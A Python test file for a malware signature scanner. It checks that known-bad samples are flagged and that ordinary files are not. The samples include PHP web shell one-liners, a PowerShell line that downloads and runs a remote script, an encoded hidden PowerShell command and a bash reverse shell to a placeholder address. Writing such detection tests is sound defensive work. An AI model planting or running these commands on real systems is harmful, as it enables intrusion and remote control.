from pathlib import Path


def _scan(tmp_path):
    from backend.scr import core
    sigs = core.load_signatures(Path('backend/scr/signatures.json').resolve())
    matches = core.scan_path(str(tmp_path), sigs, max_size=core.SCAN_MAX_SIZE)
    return {Path(m['file']).name for m in matches}


def test_known_bad_samples_are_detected(tmp_path):
    samples = {
        'eicar.com': 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*',
        'shell1.php': '<?php eval(base64_decode("ZWNobyAxOw==")); ?>',
        'shell2.php': '<?php system($_GET["cmd"]); ?>',
        'shell3.php': '<?php assert($_POST["x"]); ?>',
        'ps1.txt': 'powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA',
        'ps2.txt': "IEX (New-Object Net.WebClient).DownloadString('http://x/a.ps1')",
        'rev.sh': 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1',
    }
    for name, content in samples.items():
        (tmp_path / name).write_text(content, encoding='utf-8')
    assert _scan(tmp_path) == set(samples)


def test_ordinary_files_are_not_flagged(tmp_path):
    (tmp_path / 'photo.jpg').write_bytes(b'\xff\xd8\xff\xe0' + b'\x00' * 64)
    (tmp_path / 'program.exe').write_bytes(b'MZ\x90\x00' + b'\x00' * 64)
    (tmp_path / 'script.py').write_text('import os\nos.system("ls")\nexec(code)\neval("1+1")\n', encoding='utf-8')
    (tmp_path / 'page.php').write_text('<?php echo base64_decode($data); exec("date"); ?>', encoding='utf-8')
    (tmp_path / 'image.html').write_text('<img src="data:image/png;base64,' + 'A' * 400 + '">', encoding='utf-8')
    (tmp_path / 'server.conf').write_text('listen 192.168.1.10:8080\n', encoding='utf-8')
    (tmp_path / 'deploy.ps1').write_text('Invoke-Expression $cmd\n', encoding='utf-8')
    assert _scan(tmp_path) == set()
